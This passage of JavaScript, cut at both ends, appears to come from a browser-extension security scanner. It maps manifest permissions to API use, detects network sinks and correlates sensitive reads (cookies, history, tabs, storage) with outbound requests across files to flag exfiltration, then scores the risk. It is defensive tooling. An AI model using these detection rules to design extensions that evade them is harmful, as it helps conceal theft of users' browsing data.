        risks.push({ type: 'inline-script-html', severity: 'medium', file: filename, line, column: 0, sink: '<script>inline</script>', description: 'Inline <script> block found in extension HTML (violates standard extension CSP and weakens XSS isolation).', remediation: 'Move inline logic into a local external .js file referenced via <script src="...">.' });
      }
    }
    return risks;
  }

  function classifyVendorBundle(filename, source) {
    const bytes = typeof source === 'string' ? source.length : 0;
    if (bytes < 100000) return { skip: false, reason: null, bytes };
    const head = source.slice(0, 1500);
    if (VENDOR_FILENAME_RE.test(filename) && VENDOR_BANNER_RE.test(head) && !BROWSER_API_TOKEN_RE.test(source)) {
      return { skip: true, reason: 'Matched verified large vendor library (>=100 KB, zero extension APIs)', bytes };
    }
    return { skip: false, reason: null, bytes };
  }

  function resolveImportPath(fromFile, spec, knownFiles) {
    if (!spec || typeof spec !== 'string') return null;
    if (!spec.startsWith('.') && !spec.startsWith('/')) return null;
    const base = resolveRelativePath(fromFile, spec);
    if (!base) return null;
    if (knownFiles.has(base)) return base;
    for (const ext of ['.js', '.mjs', '/index.js', '/index.mjs']) {
      if (knownFiles.has(base + ext)) return base + ext;
    }
    return null;
  }

  function summarizeBlockSignals(node, detectedApis, sinks) {
    if (!node || !node.loc) return { sensitiveApis: [], sinks: [] };
    const startLine = node.loc.start.line;
    const endLine = node.loc.end.line;
    return {
      sensitiveApis: detectedApis.filter(a => a.line >= startLine && a.line <= endLine && isSensitiveSource(a.apiPath)),
      sinks: sinks.filter(s => s.line >= startLine && s.line <= endLine),
    };
  }

  function buildModuleExportIndex(fileRecords) {
    const index = new Map();
    for (const rec of fileRecords) {
      const namedExports = new Map();
      let defaultExport = null;
      if (!rec.ast || (typeof rec.content === 'string' && !rec.content.includes('export'))) {
        index.set(rec.file, { namedExports, defaultExport });
        continue;
      }
      const resolveExportId = (name) => {
        if (name === 'browser' || name === 'chrome') return { kind: 'alias', target: name };
        if (rec.aliasMap.has(name)) return { kind: 'alias', target: rec.aliasMap.get(name) };
        if (rec.destructuredMap.has(name)) return { kind: 'destructured', target: rec.destructuredMap.get(name) };
        return null;
      };
      getWalk().simple(rec.ast, {
        ExportNamedDeclaration(node) {
          if (node.declaration?.type === 'VariableDeclaration') {
            for (const decl of node.declaration.declarations) {
              if (decl.id.type === 'Identifier') {
                const resolved = resolveExportId(decl.id.name);
                if (resolved) namedExports.set(decl.id.name, resolved);
                else {
                  const sig = summarizeBlockSignals(decl, rec.detectedApis, rec.sinks);
                  if (sig.sensitiveApis.length > 0 || sig.sinks.length > 0) namedExports.set(decl.id.name, { kind: 'helper', ...sig, file: rec.file });
                }
              }
            }
          } else if (node.declaration?.type === 'FunctionDeclaration' && node.declaration.id) {
            const sig = summarizeBlockSignals(node.declaration, rec.detectedApis, rec.sinks);
            if (sig.sensitiveApis.length > 0 || sig.sinks.length > 0) namedExports.set(node.declaration.id.name, { kind: 'helper', ...sig, file: rec.file });
          }
          for (const spec of node.specifiers || []) {
            if (spec.local?.name && spec.exported?.name) {
              const resolved = resolveExportId(spec.local.name);
              if (resolved) namedExports.set(spec.exported.name, resolved);
            }
          }
        },
        ExportDefaultDeclaration(node) {
          const decl = node.declaration;
          if (decl.type === 'Identifier') defaultExport = resolveExportId(decl.name);
          else if (decl.type === 'FunctionDeclaration' || decl.type === 'ArrowFunctionExpression' || decl.type === 'FunctionExpression') {
            const sig = summarizeBlockSignals(decl, rec.detectedApis, rec.sinks);
            if (sig.sensitiveApis.length > 0 || sig.sinks.length > 0) defaultExport = { kind: 'helper', ...sig, file: rec.file };
          }
        },
        AssignmentExpression(node) {
          if (node.left.type !== 'MemberExpression' || node.left.computed) return;
          if (node.left.object.type === 'Identifier' && node.left.object.name === 'module' && node.left.property.name === 'exports' && node.right.type === 'Identifier') {
            defaultExport = resolveExportId(node.right.name);
          } else if (node.left.object.type === 'Identifier' && node.left.object.name === 'exports' && node.left.property.type === 'Identifier') {
            const expName = node.left.property.name;
            if (node.right.type === 'Identifier') {
              const resolved = resolveExportId(node.right.name);
              if (resolved) namedExports.set(expName, resolved);
            } else {
              const sig = summarizeBlockSignals(node.right, rec.detectedApis, rec.sinks);
              if (sig.sensitiveApis.length > 0 || sig.sinks.length > 0) namedExports.set(expName, { kind: 'helper', ...sig, file: rec.file });
            }
          }
        },
      });
      index.set(rec.file, { namedExports, defaultExport });
    }
    return index;
  }

  function resolveCrossFileBindings(ast, filename, exportIndex, knownFiles) {
    const importedAliases = new Map();
    const importedDestructured = new Map();
    const importedSensitiveHelpers = [];
    const importedSinkHelpers = [];
    if (!ast) return { importedAliases, importedDestructured, importedSensitiveHelpers, importedSinkHelpers };

    const applyBinding = (localName, entry, sourceFile) => {
      if (!entry || !localName) return;
      if (entry.kind === 'alias') importedAliases.set(localName, entry.target);
      else if (entry.kind === 'destructured') importedDestructured.set(localName, entry.target);
      else if (entry.kind === 'helper') {
        if (entry.sensitiveApis?.length > 0) importedSensitiveHelpers.push({ localName, sourceFile, apis: entry.sensitiveApis });
        if (entry.sinks?.length > 0) importedSinkHelpers.push({ localName, sourceFile, sinks: entry.sinks });
      }
    };

    getWalk().simple(ast, {
      ImportDeclaration(node) {
        const targetFile = resolveImportPath(filename, node.source?.value, knownFiles);
        if (!targetFile) return;
        const mod = exportIndex.get(targetFile);
        if (!mod) return;
        for (const spec of node.specifiers || []) {
          if (spec.type === 'ImportDefaultSpecifier') applyBinding(spec.local.name, mod.defaultExport, targetFile);
          else if (spec.type === 'ImportSpecifier') applyBinding(spec.local.name, mod.namedExports.get(spec.imported.name), targetFile);
        }
      },
      VariableDeclaration(node) {
        for (const decl of node.declarations) {
          if (!decl.init || decl.init.type !== 'CallExpression') continue;
          const { callee, arguments: args } = decl.init;
          if (callee.type !== 'Identifier' || callee.name !== 'require' || args[0]?.type !== 'Literal') continue;
          const targetFile = resolveImportPath(filename, args[0].value, knownFiles);
          if (!targetFile) continue;
          const mod = exportIndex.get(targetFile);
          if (!mod) continue;
          if (decl.id.type === 'Identifier') applyBinding(decl.id.name, mod.defaultExport, targetFile);
          else if (decl.id.type === 'ObjectPattern') {
            for (const prop of decl.id.properties) {
              if (prop.type !== 'Property' || prop.key.type !== 'Identifier') continue;
              const localName = prop.value.type === 'Identifier' ? prop.value.name : prop.key.name;
              applyBinding(localName, mod.namedExports.get(prop.key.name), targetFile);
            }
          }
        }
      },
    });
    return { importedAliases, importedDestructured, importedSensitiveHelpers, importedSinkHelpers };
  }

  function detectCrossFileExfiltration(fileSummaries) {
    const risks = [];
    const seenPairs = new Set();
    const addCross = ({ sourceFile, sinkFile, sourceApis, sinks, via }) => {
      const key = `${sourceFile}=>${sinkFile}:${sourceApis.map(a => a.apiPath).sort().join(',')}`;
      if (seenPairs.has(key)) return;
      seenPairs.add(key);
      const sourcePaths = [...new Set(sourceApis.map(a => a.apiPath))];
      const sinkNames = [...new Set(sinks.map(s => s.sink))];
      const hasHighSensitivity = sourceApis.some(a => isHighSensitivitySource(a.apiPath));
      risks.push({
        type: 'potential-exfiltration-risk',
        scope: 'cross-file',
        severity: hasHighSensitivity ? 'critical' : 'medium',
        file: `${sourceFile} -> ${sinkFile}`,
        sourceFile,
        sinkFile,
        sources: sourcePaths,
        sinks: sinkNames,
        lines: { source: sourceApis[0]?.line ?? 1, sink: sinks[0]?.line ?? 1 },
        description: hasHighSensitivity
          ? `Cross-file data flow (${via}): sensitive read (${sourcePaths.join(', ')}) in ${sourceFile} connects to outbound request (${sinkNames.join(', ')}) in ${sinkFile}.`
          : `Cross-file storage flow (${via}): extension storage (${sourcePaths.join(', ')}) in ${sourceFile} connects to outbound request (${sinkNames.join(', ')}) in ${sinkFile}; review if syncing user data.`,
      });
    };

    for (const f of fileSummaries) {
      if (f.sinks.length > 0 && f.importedSensitiveHelpers.length > 0) {
        for (const imp of f.importedSensitiveHelpers) {
          if (imp.sourceFile !== f.file) addCross({ sourceFile: imp.sourceFile, sinkFile: f.file, sourceApis: imp.apis, sinks: f.sinks, via: `import ${imp.localName}()` });
        }
      }
      const localSensitive = f.detectedApis.filter(a => isSensitiveSource(a.apiPath));
      if (localSensitive.length > 0 && f.importedSinkHelpers.length > 0) {
        for (const imp of f.importedSinkHelpers) {
          if (imp.sourceFile !== f.file) addCross({ sourceFile: f.file, sinkFile: imp.sourceFile, sourceApis: localSensitive, sinks: imp.sinks, via: `helper ${imp.localName}()` });
        }
      }
      if (f.importedSensitiveHelpers.length > 0 && f.importedSinkHelpers.length > 0) {
        for (const impSens of f.importedSensitiveHelpers) {
          for (const impSink of f.importedSinkHelpers) {
            if (impSens.sourceFile !== impSink.sourceFile) {
              addCross({
                sourceFile: impSens.sourceFile,
                sinkFile: impSink.sourceFile,
                sourceApis: impSens.apis,
                sinks: impSink.sinks,
                via: `${f.file}: ${impSens.localName}() -> ${impSink.localName}()`,
              });
            }
          }
        }
      }
    }

    const senders = fileSummaries.filter(
      f => f.detectedApis.some(a => isSensitiveSource(a.apiPath)) &&
           f.detectedApis.some(a => a.apiPath.endsWith('runtime.sendMessage') || a.apiPath.endsWith('runtime.connect') || a.apiPath.endsWith('tabs.sendMessage'))
    );
    const receivers = fileSummaries.filter(
      f => (f.sinks.length > 0 || f.importedSinkHelpers.length > 0) && f.detectedApis.some(a => a.apiPath.endsWith('runtime.onMessage') || a.apiPath.endsWith('runtime.onConnect'))
    );
    for (const sender of senders) {
      for (const receiver of receivers) {
        if (sender.file === receiver.file) continue;
        const receiverSinks = [...receiver.sinks, ...receiver.importedSinkHelpers.flatMap(h => h.sinks)];
        addCross({ sourceFile: sender.file, sinkFile: receiver.file, sourceApis: sender.detectedApis.filter(a => isSensitiveSource(a.apiPath)), sinks: receiverSinks, via: 'runtime messaging' });
      }
    }
    return risks;
  }

  const HIGH_RISK_APIS = new Set([
    'cookies', 'history', 'webRequest', 'webRequestBlocking', 'proxy',
    'management', 'browsingData', 'privacy', 'nativeMessaging', 'debugger', 'userScripts',
  ]);

  function computeSecurityProfile({
    hostPermissions = [],
    findings = [],
    hostFindings = [],
    exfiltrationRisks = [],
    injectionRisks = [],
    parseErrors = [],
    unresolvedAccesses = [],
  }) {
    const clamp = (v, min, max) => Math.max(min, Math.min(max, v));
    const catStatus = (pct) => (pct === 0 ? 'clean' : pct < 30 ? 'low' : pct < 60 ? 'moderate' : pct < 85 ? 'high' : 'critical');
    const gradeFromScore = (score) => {
      if (score === 0) return { grade: 'Safe', riskLabel: 'SAFE' };
      if (score < 25) return { grade: 'Low', riskLabel: 'LOW RISK' };
      if (score < 50) return { grade: 'Risky', riskLabel: 'RISKY' };
      if (score < 75) return { grade: 'Mid-Critical', riskLabel: 'MID-CRITICAL' };
      return { grade: 'Critical', riskLabel: 'CRITICAL' };
    };
    const highlights = [];
    const threats = [];

    // 1. Permission Threat Hygiene (Normal supported APIs = 0 points)
    const unused = findings.filter(f => f.label === 'potentially-unused');
    const undeclared = findings.filter(f => f.label === 'detected-usage-not-declared');
    const uncertain = findings.filter(f => f.label === 'uncertain');
    let permPoints = 0;
    let permTag = 'Clean';

    if (undeclared.length > 0) {
      const highRiskUndec = undeclared.filter(u => HIGH_RISK_APIS.has(u.permission));
      permPoints += highRiskUndec.length > 0
        ? clamp(35 + (undeclared.length - 1) * 15, 0, 55)
        : clamp(20 + (undeclared.length - 1) * 10, 0, 40);
      permTag = `${undeclared.length} Undeclared`;
      highlights.push(`${undeclared.length} permission(s) used in code without manifest declaration`);
      threats.push({
        level: highRiskUndec.length > 0 ? 'mid-critical' : 'risky',
        category: 'Permission',
        title: `Undeclared permission usage (${undeclared.map(u => u.permission).join(', ')})`,
        detail: undeclared[0].description,
      });
    }
    if (unused.length > 0) {
      permPoints += clamp(unused.length * 4, 0, 12);
      if (permTag === 'Clean') permTag = `${unused.length} Unused`;
      highlights.push(`${unused.length} declared permission(s) appear unused (cleanup suggested)`);
    }
    if (uncertain.length > 0 || parseErrors.length > 0 || unresolvedAccesses.length > 0) {
      permPoints += 8;
      if (permTag === 'Clean') permTag = 'Uncertain';
      highlights.push('Dynamic property access or parse error prevented checking some calls');
    }
    permPoints = clamp(permPoints, 0, 55);
    const permPct = clamp(Math.round((permPoints / 55) * 100), 0, 100);

    // 2. Host & Attack Surface Threat Scope (up to 35 points)
    const broadHosts = hostFindings.filter(h => h.type === 'broad-host');
    const broadCs = hostFindings.filter(h => h.type === 'broad-content-script');
    const broadExt = hostFindings.filter(h => h.type === 'broad-externally-connectable' || h.type === 'broad-web-accessible');
    const wildcards = hostFindings.filter(h => h.type === 'wildcard-domain');
    const primaryBroad = broadHosts.length + broadCs.length;
    const secondaryBroad = broadExt.length + wildcards.length;

    let hostPoints = 0;
    let hostTag = 'Clean';
    if (primaryBroad > 0 || secondaryBroad > 0) {
      hostPoints = clamp(primaryBroad * 22 + secondaryBroad * 10, 0, 35);
      hostTag = primaryBroad > 0 ? 'All Sites' : 'Broad Wildcard';
      if (broadHosts.length > 0) {
        const msg = `Broad host access (${broadHosts.map(h => h.declared).join(', ')})`;
        highlights.push(msg);
        threats.push({ level: 'risky', category: 'Host Scope', title: msg, detail: broadHosts[0].description });
      }
      if (broadCs.length > 0) {
        const msg = `Content script runs across broad websites (${broadCs[0].declared})`;
        highlights.push(msg);
        threats.push({ level: 'risky', category: 'Host Scope', title: msg, detail: broadCs[0].description });
      }
      if (broadExt.length > 0) {
        threats.push({ level: 'risky', category: 'Surface', title: `Broad website messaging (${broadExt[0].declared})`, detail: broadExt[0].description });
      }
    } else if (hostPermissions.some(h => h === '<all_urls>' || h === '*://*/*')) {
      hostPoints = 22;
      hostTag = 'All Sites';
      threats.push({ level: 'risky', category: 'Host Scope', title: 'Extension requests access to all websites', detail: 'Broad wildcard host pattern declared.' });
    }
    const hostPct = clamp(Math.round((hostPoints / 35) * 100), 0, 100);

    // 3. Data Exfiltration Threat Level (up to 90 points; storage-only stays low/caution)
    const crossExfil = exfiltrationRisks.filter(r => r.scope === 'cross-file' && r.severity !== 'medium');
    const highExfil = exfiltrationRisks.filter(r => r.scope !== 'cross-file' && r.severity !== 'medium');
    const medExfil = exfiltrationRisks.filter(r => r.severity === 'medium');
    let exfilPoints = 0;
    let exfilTag = 'None';
    if (crossExfil.length > 0) {
      exfilPoints = clamp(75 + (crossExfil.length - 1) * 5, 0, 90);
      exfilTag = 'Cross-File Leak';
      highlights.unshift('Cross-file data flow links sensitive user data to an outbound network request');
      for (const r of crossExfil) {
        threats.unshift({
          level: 'critical',
          category: 'Data Leak',
          title: `Cross-file exfiltration risk (${r.file})`,
          detail: r.description,
        });
      }
    } else if (highExfil.length > 0) {
      exfilPoints = clamp(60 + (highExfil.length - 1) * 8, 0, 80);
      exfilTag = `${highExfil.length} Leak Threat`;
      highlights.unshift(`Sensitive user data access co-occurs with outbound network requests in ${highExfil.length} script(s)`);
      for (const r of highExfil) {
        threats.push({
          level: 'mid-critical',
          category: 'Data Leak',
          title: `Sensitive data & network sink (${r.file})`,
          detail: r.description,
        });
      }
    } else if (medExfil.length > 0) {
      exfilPoints = 15;
      exfilTag = 'Storage + Net';
      highlights.push('Extension storage access co-occurs with network requests (advisory)');
    }
    const exfilPct = clamp(Math.round((exfilPoints / 80) * 100), 0, 100);

    // 4. Toxic Code & Dynamic Injection Threat Level (static HTML templates already ignored)
    const critInj = injectionRisks.filter(r => r.severity === 'critical');
    const highInj = injectionRisks.filter(r => r.severity === 'high');
    const medInj = injectionRisks.filter(r => r.severity === 'medium');
    let injPoints = 0;
    let injTag = 'None';
    if (critInj.length > 0) {
      injPoints += clamp(75 + (critInj.length - 1) * 10, 0, 90);
      injTag = `${critInj.length} Critical Sink`;
      highlights.unshift(`${critInj.length} critical code/remote-script injection risk(s) (${critInj[0].sink})`);
      for (const inj of critInj) {
        threats.unshift({
          level: 'critical',
          category: 'Injection',
          title: `${inj.sink} (${inj.file} L${inj.line})`,
          detail: inj.description,
        });
      }
    }
    if (highInj.length > 0) {
      injPoints += clamp(26 + (highInj.length - 1) * 10, 0, 50);
      if (injTag === 'None') injTag = `${highInj.length} Dynamic XSS`;
      if (critInj.length === 0) highlights.push(`${highInj.length} dynamic HTML/timer injection sink(s) detected (${highInj[0].sink})`);
      for (const inj of highInj) {
        threats.push({
          level: 'risky',
          category: 'Injection',
          title: `Dynamic ${inj.sink} (${inj.file} L${inj.line})`,
          detail: inj.description,
        });
      }
    }
    if (medInj.length > 0) {
      injPoints += clamp(medInj.length * 4, 0, 10);
      if (injTag === 'None') injTag = `${medInj.length} Notice`;
    }
    injPoints = clamp(injPoints, 0, 90);
    const injPct = clamp(Math.round((injPoints / 90) * 100), 0, 100);

    const score = clamp(permPoints + hostPoints + exfilPoints + injPoints, 0, 100);
    const { grade, riskLabel } = gradeFromScore(score);
    const priorityOrder = { critical: 0, 'mid-critical': 1, risky: 2 };
    threats.sort((a, b) => (priorityOrder[a.level] ?? 9) - (priorityOrder[b.level] ?? 9));

    let summary = 'Safe: no critical, mid-critical, or risky threats found.';
    if (score >= 75) summary = 'Critical threat: active code execution, cross-file data leak, or remote script loading detected.';
    else if (score >= 50) summary = 'Mid-critical threat: sensitive data leak channel or high-risk undeclared permission detected.';
    else if (score >= 25) summary = 'Risky patterns found: broad site permissions or dynamic DOM injection sinks need review.';
    else if (score > 0) summary = 'Low advisory score: minor permission cleanup or routine storage+network caution only.';

    return {
      score,
      grade,
      riskLabel,
      summary,
      prioritizedThreats: threats.slice(0, 12),
      categories: {
        permissions: { score: permPct, points: permPoints, maxPoints: 55, status: catStatus(permPct), tag: permTag },
        hostAccess: { score: hostPct, points: hostPoints, maxPoints: 35, status: catStatus(hostPct), tag: hostTag },
        exfiltration: { score: exfilPct, points: exfilPoints, maxPoints: 80, status: catStatus(exfilPct), tag: exfilTag },
        injection: { score: injPct, points: injPoints, maxPoints: 90, status: catStatus(injPct), tag: injTag },
      },
      highlights: [...new Set(highlights)].slice(0, 5),
    };
  }

  function extractNetworkSinks(ast, filename) {
    const sinks = [];
    const fetchAliases = new Set(['fetch']);
    getWalk().simple(ast, {
      VariableDeclarator(node) {
        if (node.id.type !== 'Identifier' || !node.init) return;
        const init = node.init;
        if (init.type === 'Identifier' && fetchAliases.has(init.name)) {
          fetchAliases.add(node.id.name);
        } else if (init.type === 'MemberExpression' && !init.computed && init.object.type === 'Identifier' &&
            GLOBAL_WRAPPERS.has(init.object.name) && init.property.type === 'Identifier' && init.property.name === 'fetch') {
          fetchAliases.add(node.id.name);
        }
      },
      CallExpression(node) {
        let callee = node.callee;
        if (callee.type === 'ChainExpression') callee = callee.expression;
        if (callee.type === 'Identifier' && fetchAliases.has(callee.name)) {
          sinks.push({ sink: 'fetch', file: filename, line: node.loc.start.line, column: node.loc.start.column });
          return;
        }
        if (callee.type === 'MemberExpression' && !callee.computed && callee.property.type === 'Identifier') {
          if (callee.object.type === 'Identifier' && GLOBAL_WRAPPERS.has(callee.object.name) && callee.property.name === 'fetch') {
            sinks.push({ sink: 'fetch', file: filename, line: node.loc.start.line, column: node.loc.start.column });
            return;
          }
          if (callee.object.type === 'Identifier' && callee.object.name === 'navigator' && callee.property.name === 'sendBeacon') {
            sinks.push({ sink: 'navigator.sendBeacon', file: filename, line: node.loc.start.line, column: node.loc.start.column });
          }
        }
      },
      NewExpression(node) {
        const callee = node.callee;
        if (callee.type === 'Identifier' && (callee.name === 'XMLHttpRequest' || callee.name === 'WebSocket')) {
          sinks.push({ sink: callee.name, file: filename, line: node.loc.start.line, column: node.loc.start.column });
        } else if (callee.type === 'MemberExpression' && !callee.computed && callee.object.type === 'Identifier' &&
            GLOBAL_WRAPPERS.has(callee.object.name) && callee.property.type === 'Identifier' &&
            (callee.property.name === 'XMLHttpRequest' || callee.property.name === 'WebSocket')) {
          sinks.push({ sink: callee.property.name, file: filename, line: node.loc.start.line, column: node.loc.start.column });
        }
      },
    });
    return sinks;
  }

  function correlateExfiltration({ filename, detectedApis, sinks }) {
    const risks = [];
    const sensitiveApis = detectedApis.filter(api => isSensitiveSource(api.apiPath));

    if (sensitiveApis.length > 0 && sinks.length > 0) {
      const sourcePaths = [...new Set(sensitiveApis.map(a => a.apiPath))];
      const sinkNames = [...new Set(sinks.map(s => s.sink))];
      const hasCriticalSource = sensitiveApis.some(a => isHighSensitivitySource(a.apiPath));
      risks.push({
        type: 'potential-exfiltration-risk',
        severity: hasCriticalSource ? 'high' : 'medium',
        file: filename,
        sources: sourcePaths,
        sinks: sinkNames,
        lines: { source: sensitiveApis[0].line, sink: sinks[0].line },
        description: hasCriticalSource
          ? `Sensitive API access (${sourcePaths.join(', ')}) co-occurs with outbound network request (${sinkNames.join(', ')}) in same file.`
          : `Extension storage (${sourcePaths.join(', ')}) co-occurs with outbound request (${sinkNames.join(', ')}); review if syncing user data.`,
      });
    }
    return risks;
  }

  function classifyFindings(declaredPermissions, detectedApis, unresolvedAccesses, parseErrors, contextHints = null) {
    const hasParseErrors = parseErrors.length > 0;
    const hasUnresolved = unresolvedAccesses.length > 0;

    const enrichedApis = detectedApis.map(api => {
      const mapping = lookupPermission(api.apiPath);
      return { ...api, requiredPermission: mapping.requiredPermission, mapped: mapping.mapped };
    });

    const detectedPermissions = new Map();
    const unmappedApis = [];

    for (const api of enrichedApis) {
      if (!api.mapped) {
        unmappedApis.push(api);
        continue;
      }
      if (api.requiredPermission === null) continue;
      if (!detectedPermissions.has(api.requiredPermission)) {
        detectedPermissions.set(api.requiredPermission, []);
      }
      detectedPermissions.get(api.requiredPermission).push(api);
    }

    const contextualSupported = new Map();
    if (contextHints) {
      if (contextHints.tabsSensitiveRead) {
        contextualSupported.set('tabs', 'Contextual usage detected: code reads sensitive tab properties (url/title/favIconUrl) or captures visible tab.');
      }
      if (contextHints.webRequestBlocking) {
        contextualSupported.set('webRequestBlocking', "Contextual usage detected: webRequest listener specifies 'blocking' in extraInfoSpec.");
      }
      if (contextHints.clipboardRead) contextualSupported.set('clipboardRead', 'Contextual usage detected: clipboard read.');
      if (contextHints.clipboardWrite) contextualSupported.set('clipboardWrite', 'Contextual usage detected: clipboard write.');
      if (contextHints.geolocation) contextualSupported.set('geolocation', 'Contextual usage detected: navigator.geolocation.');
      if (contextHints.storageUsed) contextualSupported.set('storage', 'Contextual usage detected: browser.storage.* calls support declared storage permission.');
      if (contextHints.activeTabUsed) contextualSupported.set('activeTab', 'Contextual usage detected: active-tab scripting, capture, or query APIs align with activeTab permission.');
      if (contextHints.declarativeNetRequestRules) {
        contextualSupported.set('declarativeNetRequest', 'Manifest declares static declarative_net_request rule_resources.');
        contextualSupported.set('declarativeNetRequestWithHostAccess', 'Manifest declares static declarative_net_request rule_resources.');
        contextualSupported.set('declarativeNetRequestFeedback', 'Manifest declares static declarative_net_request rule_resources.');
      }
    }

    const findings = [];

    for (const perm of declaredPermissions) {
      if (INDETERMINATE_STATIC_PERMISSIONS.has(perm)) {
        findings.push({
          permission: perm,
          label: 'info',
          description: `Permission '${perm}' controls runtime browser behavior and cannot be verified statically.`,
          evidence: [],
        });
      } else if (detectedPermissions.has(perm)) {
        findings.push({
          permission: perm,
          label: 'supported-by-detected-usage',
          description: `Declared permission '${perm}' has detected API usage evidence in code.`,
          evidence: detectedPermissions.get(perm),
        });
      } else if (contextualSupported.has(perm)) {
        findings.push({
          permission: perm,
          label: 'supported-by-detected-usage',
          description: contextualSupported.get(perm),
          evidence: enrichedApis.filter(a => a.namespacePath?.endsWith(`.${perm}`) || a.namespacePath?.endsWith('.webRequest') || (perm === 'activeTab' && (a.namespacePath?.endsWith('.scripting') || a.namespacePath?.endsWith('.tabs')))).slice(0, 5),
        });
      } else if (hasParseErrors || hasUnresolved) {
        findings.push({
          permission: perm,
          label: 'uncertain',
          description: `Cannot reliably assess permission '${perm}': parse error or dynamic code detected.`,
          evidence: [],
        });
      } else {
        const extraTabsNote = perm === 'tabs' && enrichedApis.some(a => a.namespacePath?.endsWith('.tabs'))
          ? ' Basic browser.tabs calls (e.g. create/sendMessage/query without url/title) do not require tabs permission.'
          : '';
        findings.push({
          permission: perm,
          label: 'potentially-unused',
          description: `No detected API usage for permission '${perm}' in analyzed files.${extraTabsNote}`,
          evidence: [],
        });
      }
    }

    for (const [perm, apis] of detectedPermissions) {
      if (!declaredPermissions.includes(perm)) {
        findings.push({
          permission: perm,
          label: 'detected-usage-not-declared',
          description: `API usage requiring permission '${perm}' was detected but is NOT declared in manifest.`,
          evidence: apis,
        });
      }
    }

    const ONLY_WHEN_DECLARED = new Set(['storage', 'activeTab', 'declarativeNetRequest', 'declarativeNetRequestWithHostAccess', 'declarativeNetRequestFeedback']);
    for (const [perm, reason] of contextualSupported) {
      if (ONLY_WHEN_DECLARED.has(perm)) continue;
      if (!declaredPermissions.includes(perm) && !detectedPermissions.has(perm)) {
        findings.push({
          permission: perm,
          label: 'detected-usage-not-declared',
          description: `${reason} Permission '${perm}' is NOT declared in manifest.`,
          evidence: [],
        });
      }
    }

    for (const api of unmappedApis) {
      findings.push({
        permission: null,
        label: 'unmapped-api',
        description: `API path '${api.apiPath}' was detected but is not covered by the permission map.`,
        evidence: [api],
      });
    }

    return { findings, enrichedApis };
  }

  function normalizeExtPath(p) {
    if (!p || typeof p !== 'string') return '';
    const cleaned = p.replace(/\\/g, '/').replace(/^\/+/, '');
    const parts = [];
    for (const seg of cleaned.split('/')) {
      if (!seg || seg === '.') continue;
      if (seg === '..') parts.pop();
      else parts.push(seg);
    }
    return parts.join('/');
  }

  function resolveRelativePath(baseFile, target) {
    if (!target || typeof target !== 'string') return '';
    if (/^(https?|data|moz-extension|chrome-extension):/i.test(target)) return '';
    if (target.startsWith('/')) return normalizeExtPath(target);
    const idx = baseFile.lastIndexOf('/');
    const dir = idx >= 0 ? baseFile.slice(0, idx + 1) : '';
    return normalizeExtPath(dir + target);
  }

  function extractHtmlScriptSrcs(htmlSource, htmlPath) {
    const scripts = [];
    if (!htmlSource || typeof htmlSource !== 'string') return scripts;
    const scriptTagRegex = /<script\b([^>]*)>/gi;
    const srcAttrRegex = /\bsrc\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i;
    let match;
    while ((match = scriptTagRegex.exec(htmlSource)) !== null) {
      const srcMatch = srcAttrRegex.exec(match[1]);
      if (!srcMatch) continue;
      const rawSrc = (srcMatch[1] ?? srcMatch[2] ?? srcMatch[3] ?? '').trim();
      const resolved = resolveRelativePath(htmlPath, rawSrc);
      if (resolved) scripts.push(resolved);
    }
    return scripts;
  }

  function extractJsScriptLoads(ast, jsPath) {
    const targets = [];
    if (!ast) return targets;
    const addTarget = (raw) => {
      if (typeof raw !== 'string') return;
      const resolved = resolveRelativePath(jsPath, raw);
      if (resolved) targets.push(resolved);
    };
    getWalk().simple(ast, {
      ImportDeclaration(node) { if (node.source?.type === 'Literal') addTarget(node.source.value); },
      ImportExpression(node) { if (node.source?.type === 'Literal') addTarget(node.source.value); },
      NewExpression(node) {
        if (node.callee.type === 'Identifier' && node.callee.name === 'Worker' && node.arguments[0]?.type === 'Literal') {
          addTarget(node.arguments[0].value);
        }
      },
      CallExpression(node) {
        const callee = node.callee;
        if (callee.type === 'Identifier' && callee.name === 'importScripts') {
          for (const arg of node.arguments) {
            if (arg.type === 'Literal') addTarget(arg.value);
          }
        }
        if (callee.type === 'MemberExpression' && !callee.computed && callee.property.type === 'Identifier' &&
            callee.property.name === 'executeScript' && node.arguments[0]?.type === 'ObjectExpression') {
          for (const prop of node.arguments[0].properties) {
            if (prop.type !== 'Property' || prop.key.type !== 'Identifier') continue;
            if (prop.key.name === 'file' && prop.value.type === 'Literal') addTarget(prop.value.value);
            if (prop.key.name === 'files' && prop.value.type === 'ArrayExpression') {
              for (const el of prop.value.elements) {
                if (el?.type === 'Literal') addTarget(el.value);
              }
            }
          }
        }
      },
    });
    return targets;
  }

  function discoverEntrypoints(manifest, fileContents) {
    const entryPoints = [];
    const queue = [];
    const seenHtml = new Set();
    const reachableJs = new Set();
    const astCache = new Map();

    const enqueueJs = (rawPath, sourceLabel) => {
      const path = normalizeExtPath(rawPath);
      if (!path) return;
      entryPoints.push({ path, source: sourceLabel });
      if (fileContents.has(path) && !reachableJs.has(path)) {
        reachableJs.add(path);
        queue.push(path);
      }
    };

    const enqueueHtml = (rawPath, sourceLabel) => {
      const path = normalizeExtPath(rawPath);
      if (!path || seenHtml.has(path)) return;
      seenHtml.add(path);
      entryPoints.push({ path, source: sourceLabel });
      if (!fileContents.has(path)) return;
      for (const s of extractHtmlScriptSrcs(fileContents.get(path), path)) {
        enqueueJs(s, `${sourceLabel} (<script>)`);
      }
    };

    if (manifest.background) {
      if (Array.isArray(manifest.background.scripts)) manifest.background.scripts.forEach(s => enqueueJs(s, 'background.scripts'));
      if (typeof manifest.background.service_worker === 'string') enqueueJs(manifest.background.service_worker, 'background.service_worker');
      if (typeof manifest.background.page === 'string') enqueueHtml(manifest.background.page, 'background.page');
    }
    if (Array.isArray(manifest.content_scripts)) {
      manifest.content_scripts.forEach(cs => { if (Array.isArray(cs.js)) cs.js.forEach(s => enqueueJs(s, 'content_scripts.js')); });
    }
    const htmlKeys = [['action', 'default_popup'], ['browser_action', 'default_popup'], ['page_action', 'default_popup'], ['sidebar_action', 'default_panel'], ['options_ui', 'page']];
    htmlKeys.forEach(([parent, child]) => {
      if (manifest[parent] && typeof manifest[parent][child] === 'string') enqueueHtml(manifest[parent][child], `${parent}.${child}`);
    });
    if (typeof manifest.options_page === 'string') enqueueHtml(manifest.options_page, 'options_page');
    if (typeof manifest.devtools_page === 'string') enqueueHtml(manifest.devtools_page, 'devtools_page');
    if (manifest.side_panel && typeof manifest.side_panel.default_path === 'string') {
      enqueueHtml(manifest.side_panel.default_path, 'side_panel.default_path');
    }
    if (manifest.chrome_url_overrides && typeof manifest.chrome_url_overrides === 'object') {
